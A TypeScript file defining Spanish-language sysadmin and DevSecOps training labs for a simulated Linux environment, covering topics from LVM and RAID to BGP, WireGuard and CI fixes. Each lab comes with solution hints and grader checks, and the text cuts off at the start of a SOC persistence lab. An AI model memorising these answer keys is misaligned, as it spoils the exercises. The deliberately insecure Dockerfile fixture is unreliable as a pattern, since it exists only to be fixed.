import type { LabCheckResult } from '../types';
import type { WebLabDefinition } from './labsLinux';

function ok(id: string, label: string, passed: boolean, detail?: string): LabCheckResult {
  return { id, label, passed, detail: detail ?? (passed ? 'Correcto' : 'Pendiente o incorrecto') };
}

export const ENTERPRISE_EXTRA_LABS: WebLabDefinition[] = [
  // ==================== 1. Almacenamiento Avanzado (LVM, RAID, Logrotate) ====================
  {
    id: 'storage-medio-lvm-extend-live',
    title: 'Almacenamiento LVM: Ampliación en Caliente (pvcreate, vgcreate, lvextend)',
    track: 'lpic-101',
    environment: 'rocky',
    difficulty: 'Intermedio',
    estimatedMinutes: 14,
    lpicObjective: 'LVM / Almacenamiento',
    theory: {
      summary:
        'Logical Volume Manager (LVM) permite ampliar volúmenes lógicos en caliente sin desmontar: inicializa discos (`pvcreate`), agrúpalos (`vgcreate`), crea volúmenes (`lvcreate`) o amplíalos (`lvextend`) redimensionando el sistema de archivos (`resize2fs`).',
      keyCommands: [
        { cmd: 'pvcreate /dev/sdc1 && vgcreate vg_logs /dev/sdc1', desc: 'Crea PV y Volume Group LVM' },
        { cmd: 'lvcreate -L 10G -n lv_logs vg_logs', desc: 'Crea volumen lógico inicial' },
        { cmd: 'lvextend -L +5G /dev/vg_datos/lv_app && resize2fs /dev/vg_datos/lv_app', desc: 'Amplía en caliente LV y ext4' },
      ],
    },
    mission:
      'El volumen `/dev/vg_datos/lv_app` (10 GiB) necesita más capacidad sin parada: (1) amplíalo `+5G` con `lvextend -L +5G /dev/vg_datos/lv_app` y redimensiona su sistema de archivos con `resize2fs /dev/vg_datos/lv_app`; (2) inicializa `/dev/sdc1`, crea el grupo `vg_logs` y el volumen `lv_logs` de `8G`.',
    objectives: [
      { id: 'lvm-ext', label: 'lv_app ampliado a >= 15 GiB y sistema de archivos redimensionado' },
      { id: 'lvm-new', label: 'PV /dev/sdc1, VG vg_logs y LV lv_logs (8 GiB) creados' },
    ],
    hints: [
      'Ejecuta `lvextend -L +5G /dev/vg_datos/lv_app` y `resize2fs /dev/vg_datos/lv_app`.',
      'Ejecuta `pvcreate /dev/sdc1`, `vgcreate vg_logs /dev/sdc1` y `lvcreate -L 8G -n lv_logs vg_logs`.',
    ],
    linuxChecks: [
      {
        id: 'lvm-ext',
        label: 'lv_app ampliado a >= 15 GiB y sistema de archivos redimensionado',
        checkLinux: (sim) => {
          const lv = sim.lvmState.lvs.find((l) => l.name === 'lv_app' && l.vg === 'vg_datos');
          return ok(
            'lvm-ext',
            'lv_app ampliado a >= 15 GiB y sistema de archivos redimensionado',
            Boolean(lv && lv.sizeGB >= 15 && lv.fsSizeGB >= 15)
          );
        },
      },
      {
        id: 'lvm-new',
        label: 'PV /dev/sdc1, VG vg_logs y LV lv_logs (8 GiB) creados',
        checkLinux: (sim) =>
          ok(
            'lvm-new',
            'PV /dev/sdc1, VG vg_logs y LV lv_logs (8 GiB) creados',
            sim.lvmState.pvs.includes('/dev/sdc1') &&
              Boolean(sim.lvmState.vgs.vg_logs) &&
              sim.lvmState.lvs.some((l) => l.name === 'lv_logs' && l.vg === 'vg_logs' && l.sizeGB === 8)
          ),
      },
    ],
  },
  {
    id: 'storage-avanzado-raid-mdadm-recovery',
    title: 'Almacenamiento RAID: Recuperación de Array Degradado con mdadm',
    track: 'lpic-101',
    environment: 'debian',
    difficulty: 'Avanzado',
    estimatedMinutes: 14,
    lpicObjective: 'RAID / mdadm',
    theory: {
      summary:
        'Ante un fallo de disco en un RAID por software Linux (`mdadm --detail /dev/md0`), el procedimiento estándar consiste en marcar el disco dañado (`--fail`), retirarlo (`--remove`) e incorporar el disco de repuesto (`--add`).',
      keyCommands: [
        { cmd: 'mdadm --detail /dev/md0', desc: 'Inspecciona el estado y miembros del RAID' },
        { cmd: 'mdadm --manage /dev/md0 --fail /dev/sdb1 --remove /dev/sdb1', desc: 'Marca como fallido y extrae disco averiado' },
        { cmd: 'mdadm --manage /dev/md0 --add /dev/sdd1', desc: 'Reconstruye el RAID con disco nuevo' },
      ],
    },
    mission:
      'El RAID1 `/dev/md0` aparece degradado por fallo en `/dev/sdb1`: (1) inspecciona `mdadm --detail /dev/md0`; (2) marca `/dev/sdb1` como `faulty` y retíralo del array (`--fail /dev/sdb1 --remove /dev/sdb1`); (3) añade `/dev/sdd1` al array (`--add /dev/sdd1`) y guarda `mdadm --detail /dev/md0 > /lab/raid_ok.txt`.',
    objectives: [
      { id: 'raid-clean', label: '/dev/sdb1 retirado y /dev/sdd1 active en /dev/md0 (sin faulty)' },
      { id: 'raid-rep', label: 'Evidencia /lab/raid_ok.txt muestra clean sin degraded' },
    ],
    hints: [
      'Ejecuta `mdadm --manage /dev/md0 --fail /dev/sdb1 --remove /dev/sdb1`.',
      'Ejecuta `mdadm --manage /dev/md0 --add /dev/sdd1` y `mdadm --detail /dev/md0 > /lab/raid_ok.txt`.',
    ],
    setupLinux: (sim) => {
      sim.raidState['/dev/md0'] = {
        level: 'raid1',
        devices: [
          { dev: '/dev/sdb1', state: 'faulty' },
          { dev: '/dev/sdc1', state: 'active' },
        ],
      };
      sim.ensureDir('/lab');
    },
    linuxChecks: [
      {
        id: 'raid-clean',
        label: '/dev/sdb1 retirado y /dev/sdd1 active en /dev/md0 (sin faulty)',
        checkLinux: (sim) => {
          const devs = sim.raidState['/dev/md0']?.devices ?? [];
          return ok(
            'raid-clean',
            '/dev/sdb1 retirado y /dev/sdd1 active en /dev/md0 (sin faulty)',
            !devs.some((d) => d.dev === '/dev/sdb1' || d.state === 'faulty') &&
              devs.some((d) => d.dev === '/dev/sdd1' && d.state === 'active') &&
              devs.length >= 2
          );
        },
      },
      {
        id: 'raid-rep',
        label: 'Evidencia /lab/raid_ok.txt muestra clean sin degraded',
        checkLinux: (sim) => {
          const txt = sim.readFile('/lab/raid_ok.txt') ?? '';
          return ok('raid-rep', 'Evidencia /lab/raid_ok.txt muestra clean sin degraded', txt.includes('clean') && !txt.includes('degraded'));
        },
      },
    ],
  },
  {
    id: 'storage-basico-logrotate-cuotas',
    title: 'Mantenimiento Almacenamiento: Política logrotate y Auditoría de Cuotas',
    track: 'lpic-101',
    environment: 'debian',
    difficulty: 'Básico',
    estimatedMinutes: 10,
    lpicObjective: 'Mantenimiento Linux',
    theory: {
      summary:
        '`logrotate` automatiza la rotación, compresión (`compress`) y retención máxima (`rotate N`) de logs para evitar llenar `/var`, mientras `repquota` audita el consumo de cuotas por usuario.',
      keyCommands: [
        { cmd: 'logrotate -f /etc/logrotate.d/app', desc: 'Fuerza prueba inmediata de rotación' },
        { cmd: 'repquota /home > /lab/quotas.txt', desc: 'Exporta informe de cuotas de disco' },
      ],
    },
    mission:
      'Configura rotación automática en `/etc/logrotate.d/app` para `/var/log/app/*.log` incluyendo las directivas `daily`, `rotate 7` y `compress`. Después ejecuta `logrotate -f /etc/logrotate.d/app` y guarda el reporte de cuotas con `repquota /home > /lab/quotas.txt`.',
    objectives: [
      { id: 'lr-cfg', label: '/etc/logrotate.d/app configurado con daily, rotate 7 y compress' },
      { id: 'lr-run', label: 'logrotate -f ejecutado y cuotas exportadas a /lab/quotas.txt' },
    ],
    hints: [
      'Escribe la regla `/var/log/app/*.log { daily rotate 7 compress }` en `/etc/logrotate.d/app`.',
      'Ejecuta `logrotate -f /etc/logrotate.d/app` y `repquota /home > /lab/quotas.txt`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/etc/logrotate.d');
      sim.ensureDir('/lab');
    },
    linuxChecks: [
      {
        id: 'lr-cfg',
        label: '/etc/logrotate.d/app configurado con daily, rotate 7 y compress',
        checkLinux: (sim) => {
          const cfg = sim.readFile('/etc/logrotate.d/app') ?? '';
          return ok(
            'lr-cfg',
            '/etc/logrotate.d/app configurado con daily, rotate 7 y compress',
            cfg.includes('daily') && cfg.includes('rotate 7') && cfg.includes('compress')
          );
        },
      },
      {
        id: 'lr-run',
        label: 'logrotate -f ejecutado y cuotas exportadas a /lab/quotas.txt',
        checkLinux: (sim) => {
          const q = sim.readFile('/lab/quotas.txt') ?? '';
          return ok(
            'lr-run',
            'logrotate -f ejecutado y cuotas exportadas a /lab/quotas.txt',
            sim.logrotateRuns.includes('/etc/logrotate.d/app') && q.includes('student')
          );
        },
      },
    ],
  },

  // ==================== 2. Redes Avanzadas (IPv6, BGP, Reverse Proxy, VPN) ====================
  {
    id: 'net-medio-ipv6-linux-ios',
    title: 'Redes Avanzadas: Direccionamiento IPv6 en Linux y Cisco IOS',
    track: 'cloud-net',
    environment: 'debian',
    difficulty: 'Intermedio',
    estimatedMinutes: 12,
    lpicObjective: 'CCNA / IPv6',
    theory: {
      summary:
        'En redes Dual-Stack IPv6, los hosts Linux asignan direcciones con `ip -6 addr add` y rutas con `ip -6 route add`, mientras los routers Cisco IOS requieren habilitar `ipv6 unicast-routing` antes de definir `ipv6 route`.',
      keyCommands: [
        { cmd: 'ip -6 addr add 2001:db8:10::2/64 dev eth0', desc: 'Asigna dirección global IPv6 en Linux' },
        { cmd: 'iosctl "ipv6 unicast-routing"', desc: 'Habilita reenvío IPv6 en Cisco IOS' },
        { cmd: 'iosctl "ipv6 route ::/0 2001:db8:10::1"', desc: 'Configura ruta estática IPv6 por defecto' },
      ],
    },
    mission:
      'Configura conectividad Dual-Stack IPv6: (1) en Linux añade `2001:db8:10::2/64` en `eth0` y la ruta `default via 2001:db8:10::1`; (2) en Cisco IOS habilita `ipv6 unicast-routing` y añade `ipv6 route ::/0 2001:db8:10::1`.',
    objectives: [
      { id: 'v6-linux', label: 'IP 2001:db8:10::2/64 y ruta por defecto IPv6 en Linux' },
      { id: 'v6-ios', label: 'ipv6 unicast-routing y ruta ::/0 activas en Cisco IOS' },
    ],
    hints: [
      'Ejecuta `ip -6 addr add 2001:db8:10::2/64 dev eth0` e `ip -6 route add default via 2001:db8:10::1`.',
      'Ejecuta `iosctl "ipv6 unicast-routing"` e `iosctl "ipv6 route ::/0 2001:db8:10::1"`.',
    ],
    linuxChecks: [
      {
        id: 'v6-linux',
        label: 'IP 2001:db8:10::2/64 y ruta por defecto IPv6 en Linux',
        checkLinux: (sim) =>
          ok(
            'v6-linux',
            'IP 2001:db8:10::2/64 y ruta por defecto IPv6 en Linux',
            sim.ipv6Addrs.some((a) => a.iface === 'eth0' && a.cidr === '2001:db8:10::2/64') &&
              sim.ipv6Routes.some((r) => r.dest === 'default' && r.via === '2001:db8:10::1')
          ),
      },
      {
        id: 'v6-ios',
        label: 'ipv6 unicast-routing y ruta ::/0 activas en Cisco IOS',
        checkLinux: (sim) =>
          ok(
            'v6-ios',
            'ipv6 unicast-routing y ruta ::/0 activas en Cisco IOS',
            sim.ciscoState.ipv6UnicastRouting === true &&
              (sim.ciscoState.ipv6Routes ?? []).some((r) => r.dest === '::/0' && r.nextHop === '2001:db8:10::1')
          ),
      },
    ],
  },
  {
    id: 'net-avanzado-bgp-ebgp-ios',
    title: 'Redes Avanzadas: Enrutamiento Dinámico eBGP entre Sistemas Autónomos',
    track: 'cloud-net',
    environment: 'debian',
    difficulty: 'Avanzado',
    estimatedMinutes: 14,
    lpicObjective: 'Redes BGP',
    theory: {
      summary:
        'Border Gateway Protocol (eBGP) intercambia prefijos entre Sistemas Autónomos distintos declarando vecinos (`neighbor <ip> remote-as <ASN>`) y anunciando bloques locales exactos (`network <prefijo>`).',
      keyCommands: [
        { cmd: 'iosctl "router bgp 65001 neighbor 198.51.100.2 remote-as 65100"', desc: 'Establece sesión eBGP' },
        { cmd: 'iosctl "router bgp 65001 network 203.0.113.0/24"', desc: 'Anuncia prefijo por BGP' },
        { cmd: 'iosctl "show ip bgp summary"', desc: 'Comprueba vecinos y estado BGP' },
      ],
    },
    mission:
      'Conecta el router de borde (AS `65001`) con el ISP (AS `65100`): (1) declara el vecino eBGP `198.51.100.2` con `remote-as 65100`; (2) anuncia la red pública `203.0.113.0/24`; (3) guarda la salida de `iosctl "show ip bgp summary"` en `/lab/bgp_summary.txt`.',
    objectives: [
      { id: 'bgp-peer', label: 'Sesión eBGP AS 65001 con vecino 198.51.100.2 (AS 65100)' },
      { id: 'bgp-net', label: 'Prefijo 203.0.113.0/24 anunciado y verificado en /lab/bgp_summary.txt' },
    ],
    hints: [
      'Ejecuta `iosctl "router bgp 65001 neighbor 198.51.100.2 remote-as 65100"`.',
      'Ejecuta `iosctl "router bgp 65001 network 203.0.113.0/24"` e `iosctl "show ip bgp summary" > /lab/bgp_summary.txt`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/lab');
    },
    linuxChecks: [
      {
        id: 'bgp-peer',
        label: 'Sesión eBGP AS 65001 con vecino 198.51.100.2 (AS 65100)',
        checkLinux: (sim) =>
          ok(
            'bgp-peer',
            'Sesión eBGP AS 65001 con vecino 198.51.100.2 (AS 65100)',
            Boolean(
              sim.ciscoState.bgp &&
                sim.ciscoState.bgp.asn === 65001 &&
                sim.ciscoState.bgp.neighbors.some((n) => n.ip === '198.51.100.2' && n.remoteAs === 65100)
            )
          ),
      },
      {
        id: 'bgp-net',
        label: 'Prefijo 203.0.113.0/24 anunciado y verificado en /lab/bgp_summary.txt',
        checkLinux: (sim) => {
          const txt = sim.readFile('/lab/bgp_summary.txt') ?? '';
          return ok(
            'bgp-net',
            'Prefijo 203.0.113.0/24 anunciado y verificado en /lab/bgp_summary.txt',
            Boolean(sim.ciscoState.bgp?.networks.includes('203.0.113.0/24')) && txt.includes('203.0.113.0/24')
          );
        },
      },
    ],
  },
  {
    id: 'net-medio-nginx-reverse-proxy-ratelimit',
    title: 'Redes & Web: Nginx Reverse Proxy, Balanceo Upstream y Rate Limiting',
    track: 'devops',
    environment: 'debian',
    difficulty: 'Intermedio',
    estimatedMinutes: 14,
    lpicObjective: 'Nginx / Proxy',
    theory: {
      summary:
        'Nginx protege APIs de producción actuando como Reverse Proxy con balanceo (`upstream api_pool`) y limitación de ráfagas por IP (`limit_req_zone` + `limit_req`) para mitigar abuso o picos DDoS.',
      keyCommands: [
        { cmd: 'nginx -t', desc: 'Verifica la sintaxis del upstream y limit_req_zone' },
        { cmd: 'systemctl restart nginx', desc: 'Aplica la nueva configuración de proxy inverso' },
      ],
    },
    mission:
      'Configura `/etc/nginx/sites-enabled/api.conf` con: (1) un bloque `upstream api_pool` apuntando a `127.0.0.1:8081` y `127.0.0.1:8082`; (2) `limit_req_zone` y `limit_req` protegiendo `/`; (3) `proxy_pass http://api_pool;`. Valida con `nginx -t` y arranca `nginx`.',
    objectives: [
      { id: 'ngx-up', label: 'upstream api_pool con 8081/8082 y limit_req configurados' },
      { id: 'ngx-live', label: 'Sintaxis válida (nginx -t) y servicio nginx active' },
    ],
    hints: [
      'Asegúrate de terminar cada directiva (`limit_req_zone ...;`, `server ...;`, `proxy_pass http://api_pool;`) con `;`.',
      'Ejecuta `nginx -t` y `systemctl restart nginx`.',
    ],
    setupLinux: (sim) => {
      sim.services.set('nginx', { active: false, enabled: true });
      sim.ensureDir('/etc/nginx/sites-enabled');
      sim.writeFile('/etc/nginx/nginx.conf', 'http {\n  include /etc/nginx/sites-enabled/*.conf;\n}\n');
    },
    linuxChecks: [
      {
        id: 'ngx-up',
        label: 'upstream api_pool con 8081/8082 y limit_req configurados',
        checkLinux: (sim) => {
          const cfg = sim.readFile('/etc/nginx/sites-enabled/api.conf') ?? '';
          return ok(
            'ngx-up',
            'upstream api_pool con 8081/8082 y limit_req configurados',
            cfg.includes('upstream api_pool') &&
              cfg.includes('8081') &&
              cfg.includes('8082') &&
              cfg.includes('limit_req_zone') &&
              cfg.includes('proxy_pass http://api_pool;')
          );
        },
      },
      {
        id: 'ngx-live',
        label: 'Sintaxis válida (nginx -t) y servicio nginx active',
        checkLinux: (sim) =>
          ok(
            'ngx-live',
            'Sintaxis válida (nginx -t) y servicio nginx active',
            sim.services.get('nginx')?.active === true
          ),
      },
    ],
  },
  {
    id: 'net-avanzado-vpn-wireguard-s2s',
    title: 'Redes Avanzadas: Túnel VPN Site-to-Site WireGuard y Forwarding IP',
    track: 'cloud-net',
    environment: 'debian',
    difficulty: 'Avanzado',
    estimatedMinutes: 14,
    lpicObjective: 'VPN WireGuard',
    theory: {
      summary:
        'Para enrutar subredes corporativas entre dos sedes sobre un túnel `WireGuard` Site-to-Site es obligatorio habilitar `net.ipv4.ip_forward=1` en el kernel Linux y declarar los prefijos remotos en `AllowedIPs`.',
      keyCommands: [
        { cmd: 'sysctl -w net.ipv4.ip_forward=1', desc: 'Habilita enrutamiento entre interfaces' },
        { cmd: 'wg genkey > /etc/wireguard/private.key', desc: 'Genera clave privada del gateway' },
      ],
    },
    mission:
      'Interconecta la sede central con la delegación (`10.30.0.0/24`): (1) activa el reenvío IP del kernel (`sysctl -w net.ipv4.ip_forward=1`); (2) genera clave en `/etc/wireguard/private.key` con `wg genkey`; (3) configura `/etc/wireguard/wg-s2s.conf` con `[Interface]`, `ListenPort = 51820`, `[Peer]`, `Endpoint = 203.0.113.10:51820` y `AllowedIPs = 10.30.0.0/24`.',
    objectives: [
      { id: 's2s-fwd', label: 'Kernel net.ipv4.ip_forward = 1 activo y clave WireGuard generada' },
      { id: 's2s-cfg', label: 'wg-s2s.conf configurado con Endpoint 203.0.113.10:51820 y AllowedIPs 10.30.0.0/24' },
    ],
    hints: [
      'Ejecuta `sysctl -w net.ipv4.ip_forward=1` y `wg genkey > /etc/wireguard/private.key`.',
      'Escribe `[Interface]`, `ListenPort = 51820`, `[Peer]`, `Endpoint = 203.0.113.10:51820` y `AllowedIPs = 10.30.0.0/24` en `/etc/wireguard/wg-s2s.conf`.',
    ],
    setupLinux: (sim) => {
      sim.sysctlParams.set('net.ipv4.ip_forward', '0');
      sim.ensureDir('/etc/wireguard');
    },
    linuxChecks: [
      {
        id: 's2s-fwd',
        label: 'Kernel net.ipv4.ip_forward = 1 activo y clave WireGuard generada',
        checkLinux: (sim) =>
          ok(
            's2s-fwd',
            'Kernel net.ipv4.ip_forward = 1 activo y clave WireGuard generada',
            sim.sysctlParams.get('net.ipv4.ip_forward') === '1' &&
              (sim.readFile('/etc/wireguard/private.key') ?? '').trim().length > 10
          ),
      },
      {
        id: 's2s-cfg',
        label: 'wg-s2s.conf configurado con Endpoint 203.0.113.10:51820 y AllowedIPs 10.30.0.0/24',
        checkLinux: (sim) => {
          const cfg = sim.readFile('/etc/wireguard/wg-s2s.conf') ?? '';
          return ok(
            's2s-cfg',
            'wg-s2s.conf configurado con Endpoint 203.0.113.10:51820 y AllowedIPs 10.30.0.0/24',
            cfg.includes('Endpoint = 203.0.113.10:51820') && cfg.includes('AllowedIPs = 10.30.0.0/24')
          );
        },
      },
    ],
  },

  // ==================== 3. DevSecOps, CI/CD & Observabilidad SRE ====================
  {
    id: 'devsecops-medio-dockerfile-trivy',
    title: 'DevSecOps: Hardening de Dockerfile y Escaneo Trivy sin Hallazgos Críticos',
    track: 'devops',
    environment: 'debian',
    difficulty: 'Intermedio',
    estimatedMinutes: 12,
    lpicObjective: 'DevSecOps',
    theory: {
      summary:
        'Un `Dockerfile` seguro nunca incrusta secretos (`API_KEY`/`SECRET`) en `ENV` y siempre ejecuta la aplicación con un usuario no privilegiado (`USER appuser`) antes de pasar el escáner `trivy config`.',
      keyCommands: [
        { cmd: 'trivy config /lab/app/Dockerfile', desc: 'Audita malas prácticas y secretos en Dockerfile' },
        { cmd: 'trivy image app:1.0-distroless', desc: 'Escanea vulnerabilidades de imagen' },
      ],
    },
    mission:
      'El pipeline bloqueó `/lab/app/Dockerfile`: (1) ejecuta `trivy config /lab/app/Dockerfile` para ver los 2 fallos CRITICAL; (2) edita `/lab/app/Dockerfile` eliminando la línea `ENV API_KEY=...` y añadiendo `USER appuser`; (3) vuelve a ejecutar `trivy config /lab/app/Dockerfile` hasta obtener `Status: PASS`.',
    objectives: [
      { id: 'sec-df', label: 'Dockerfile sin API_KEY hardcodeada y con usuario no root (USER appuser)' },
      { id: 'sec-trivy', label: 'Escaneo trivy config /lab/app/Dockerfile superado con 0 CRITICAL' },
    ],
    hints: [
      'Limpia `/lab/app/Dockerfile` manteniendo `FROM python:3.12-alpine`, `WORKDIR /app`, `USER appuser` y `CMD ["python3", "app.py"]`.',
      'Vuelve a ejecutar `trivy config /lab/app/Dockerfile`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/lab/app');
      sim.writeFile(
        '/lab/app/Dockerfile',
        'FROM python:3.12-alpine\nENV API_KEY=sk_live_hardcoded_999\nWORKDIR /app\nCOPY . .\nCMD ["python3", "app.py"]\n'
      );
    },
    linuxChecks: [
      {
        id: 'sec-df',
        label: 'Dockerfile sin API_KEY hardcodeada y con usuario no root (USER appuser)',
        checkLinux: (sim) => {
          const df = sim.readFile('/lab/app/Dockerfile') ?? '';
          return ok(
            'sec-df',
            'Dockerfile sin API_KEY hardcodeada y con usuario no root (USER appuser)',
            !/API_KEY=/i.test(df) && /^\s*USER\s+(?!root\b)\S+/im.test(df)
          );
        },
      },
      {
        id: 'sec-trivy',
        label: 'Escaneo trivy config /lab/app/Dockerfile superado con 0 CRITICAL',
        checkLinux: (sim) =>
          ok(
            'sec-trivy',
            'Escaneo trivy config /lab/app/Dockerfile superado con 0 CRITICAL',
            sim.trivyScans.some((s) => s.target === '/lab/app/Dockerfile' && s.passed && s.critical === 0)
          ),
      },
    ],
  },
  {
    id: 'devsecops-medio-cicd-pipeline-fix',
    title: 'CI/CD DevOps: Reparar Pipeline GitHub Actions y Desplegar Release',
    track: 'devops',
    environment: 'debian',
    difficulty: 'Intermedio',
    estimatedMinutes: 14,
    lpicObjective: 'CI/CD Pipelines',
    theory: {
      summary:
        'Mantener pipelines CI/CD fiables implica corregir comandos rotos en `.github/workflows/ci.yml` (`npm ci && npm test`), verificar que los tests reales pasan y versionar el fix con Git.',
      keyCommands: [
        { cmd: 'python3 -m unittest /lab/repo/test_app.py', desc: 'Ejecuta la suite de tests del repositorio' },
        { cmd: 'git add . && git commit -m "fix ci"', desc: 'Registra la corrección del pipeline' },
      ],
    },
    mission:
      'El pipeline `/lab/repo/.github/workflows/ci.yml` falla por una variable errónea y ejecuta un script inexistente `run_wrong.sh`: (1) corrige `/lab/repo/.github/workflows/ci.yml` para ejecutar `python3 -m unittest test_app.py` con `NODE_ENV: production`; (2) arregla `calc()` en `/lab/repo/test_app.py` para que retorne `4` (en lugar de `5`) y confirma `python3 /lab/repo/test_app.py` sin errores; (3) haz `git add .` y `git commit` en `/lab/repo`.',
    objectives: [
      { id: 'ci-yaml', label: 'Workflow ci.yml ejecuta test_app.py con NODE_ENV: production' },
      { id: 'ci-test', label: 'Suite /lab/repo/test_app.py pasa y cambios confirmados en Git' },
    ],
    hints: [
      'Sustituye `run_wrong.sh` por `python3 /lab/repo/test_app.py` y `staging` por `production` en `ci.yml`.',
      'Edita `/lab/repo/test_app.py` para que `2 + 2 == 4` pase y commitea dentro de `/lab/repo`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/lab/repo/.github/workflows');
      sim.writeFile(
        '/lab/repo/.github/workflows/ci.yml',
        'name: CI\non: [push]\nenv:\n  NODE_ENV: broken_env\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ./run_wrong.sh\n'
      );
      sim.writeFile(
        '/lab/repo/test_app.py',
        'assert 2 + 2 == 5, "Bug en calculo"\nprint("ALL_CI_TESTS_OK")\n'
      );
      sim.execute('cd /lab/repo && git init && git add . && git commit -m "broken ci"');
    },
    linuxChecks: [
      {
        id: 'ci-yaml',
        label: 'Workflow ci.yml ejecuta test_app.py con NODE_ENV: production',
        checkLinux: (sim) => {
          const yml = sim.readFile('/lab/repo/.github/workflows/ci.yml') ?? '';
          return ok(
            'ci-yaml',
            'Workflow ci.yml ejecuta test_app.py con NODE_ENV: production',
            yml.includes('NODE_ENV: production') && yml.includes('test_app.py') && !yml.includes('run_wrong.sh')
          );
        },
      },
      {
        id: 'ci-test',
        label: 'Suite /lab/repo/test_app.py pasa y cambios confirmados en Git',
        checkLinux: (sim) => {
          const py = sim.readFile('/lab/repo/test_app.py') ?? '';
          const repo = sim.gitRepos['/lab/repo'];
          return ok(
            'ci-test',
            'Suite /lab/repo/test_app.py pasa y cambios confirmados en Git',
            py.includes('2 + 2 == 4') && Boolean(repo && repo.commits.length >= 2)
          );
        },
      },
    ],
  },
  {
    id: 'sre-avanzado-prometheus-alerts-jq',
    title: 'Observabilidad SRE: Reglas Prometheus, Validación promtool y Logs JSON (jq)',
    track: 'devops',
    environment: 'debian',
    difficulty: 'Avanzado',
    estimatedMinutes: 15,
    lpicObjective: 'Observabilidad SRE',
    theory: {
      summary:
        'En observabilidad SRE, `promtool` valida la configuración de scraping (`prometheus.yml`) y las reglas de alerta (`alerts.yml`), mientras `jq` filtra logs JSON estructurados para aislar errores críticos (`select(.level=="ERROR")`).',
      keyCommands: [
        { cmd: 'promtool check config /etc/prometheus/prometheus.yml', desc: 'Valida targets de scrape Prometheus' },
        { cmd: 'promtool check rules /etc/prometheus/alerts.yml', desc: 'Valida expresiones PromQL de alerta' },
        { cmd: 'jq \'select(.level=="ERROR") | .msg\' /var/log/api.json > /lab/errors_only.txt', desc: 'Extrae mensajes ERROR con jq' },
      ],
    },
    mission:
      'Configura el stack de observabilidad: (1) escribe `/etc/prometheus/prometheus.yml` con `scrape_configs:` y `targets: [localhost:9100]` y valídalo con `promtool check config`; (2) escribe `/etc/prometheus/alerts.yml` con `alert: High5xxRate` y `expr: rate(http_requests_5xx[5m]) > 0.05` y valídalo con `promtool check rules`; (3) filtra solo los mensajes de nivel `ERROR` de `/var/log/api.json` hacia `/lab/errors_only.txt` usando `jq`.',
    objectives: [
      { id: 'prom-cfg', label: 'prometheus.yml y alerts.yml válidos mediante promtool' },
      { id: 'sre-jq', label: '/lab/errors_only.txt contiene solo el evento ERROR extraído con jq' },
    ],
    hints: [
      'Crea `/etc/prometheus/prometheus.yml` (con `scrape_configs:` y `targets:`) y `/etc/prometheus/alerts.yml` (con `alert: High5xxRate` y `expr:`).',
      'Ejecuta `promtool check config /etc/prometheus/prometheus.yml` y `promtool check rules /etc/prometheus/alerts.yml`.',
      'Filtra con `jq \'select(.level=="ERROR") | .msg\' /var/log/api.json > /lab/errors_only.txt`.',
    ],
    setupLinux: (sim) => {
      sim.ensureDir('/etc/prometheus');
      sim.ensureDir('/var/log');
      sim.ensureDir('/lab');
      sim.writeFile(
        '/var/log/api.json',
        [
          '{"ts":"14:00:01","level":"INFO","msg":"healthcheck ok"}',
          '{"ts":"14:00:05","level":"ERROR","msg":"upstream timeout 504 on /checkout"}',
          '{"ts":"14:00:09","level":"WARN","msg":"high latency 820ms"}',
        ].join('\n') + '\n'
      );
    },
    linuxChecks: [
      {
        id: 'prom-cfg',
        label: 'prometheus.yml y alerts.yml válidos mediante promtool',
        checkLinux: (sim) =>
          ok(
            'prom-cfg',
            'prometheus.yml y alerts.yml válidos mediante promtool',
            sim.promValidated.config && sim.promValidated.rules
          ),
      },
      {
        id: 'sre-jq',
        label: '/lab/errors_only.txt contiene solo el evento ERROR extraído con jq',
        checkLinux: (sim) => {
          const out = sim.readFile('/lab/errors_only.txt') ?? '';
          return ok(
            'sre-jq',
            '/lab/errors_only.txt contiene solo el evento ERROR extraído con jq',
            out.includes('upstream timeout 504') && !out.includes('healthcheck ok')
          );
        },
      },
    ],
  },

  // ==================== 4. Correo Corporativo Postfix & SOC IR ====================
  {
    id: 'mail-medio-postfix-queue-relay',
    title: 'Correo Corporativo Linux: Relay SMTP Postfix y Cola Diferida',
    track: 'lpic-101',
    environment: 'debian',
    difficulty: 'Intermedio',
    estimatedMinutes: 12,
    lpicObjective: 'LPIC-2 Correo',
    theory: {
      summary:
        'Cuando un servidor SMTP Postfix acumula mensajes en estado `deferred` en `mailq`, hay que configurar un `relayhost` válido mediante `postconf -e` y forzar la entrega de la cola con `postqueue -f`.',
      keyCommands: [
        { cmd: 'mailq', desc: 'Lista correos retenidos en la cola SMTP' },
        { cmd: 'postconf -e "relayhost = [smtp.corp.local]:587"', desc: 'Configura smart host de salida' },
        { cmd: 'postqueue -f', desc: 'Reintenta y vacía la cola de salida' },
      ],
    },
    mission:
      'Hay alertas atrapadas en la cola SMTP: (1) inspecciona `mailq`; (2) configura el relay SMTP corporativo con `postconf -e "relayhost = [smtp.corp.local]:587"`; (3) vacía la cola ejecutando `postqueue -f` y comprueba que `mailq` queda limpia.',
    objectives: [
      { id: 'mail-relay', label: 'relayhost configurado en [smtp.corp.local]:587' },
      { id: 'mail-flush', label: 'Todos los mensajes diferidos enviados tras postqueue -f' },
    ],
    hints: [
      'Ejecuta `postconf -e "relayhost = [smtp.corp.local]:587"`.',
      'Ejecuta `postqueue -f` y verifica con `mailq`.',
    ],
    setupLinux: (sim) => {
      sim.mailState = {
        relayhost: '',
        queue: [
          { id: 'A91C01', to: 'alertas@corp.local', status: 'deferred' },
          { id: 'B42D09', to: 'finanzas@corp.local', status: 'deferred' },
        ],
      };
    },
    linuxChecks: [
      {
        id: 'mail-relay',
        label: 'relayhost configurado en [smtp.corp.local]:587',
        checkLinux: (sim) =>
          ok(
            'mail-relay',
            'relayhost configurado en [smtp.corp.local]:587',
            sim.mailState.relayhost === '[smtp.corp.local]:587'
          ),
      },
      {
        id: 'mail-flush',
        label: 'Todos los mensajes diferidos enviados tras postqueue -f',
        checkLinux: (sim) =>
          ok(
            'mail-flush',
            'Todos los mensajes diferidos enviados tras postqueue -f',
            sim.mailState.queue.length > 0 && sim.mailState.queue.every((m) => m.status === 'sent')
          ),
      },
    ],
  },
  {
    id: 'soc-avanzado-linux-persistence-ir',
    title: 'SOC Blue Team: Caza de Persistencia en Linux (Cron, SSH Keys, Backdoor)',
    track: 'security',
    environment: 'kali',
    difficulty: 'Avanzado',
    estimatedMinutes: 16,
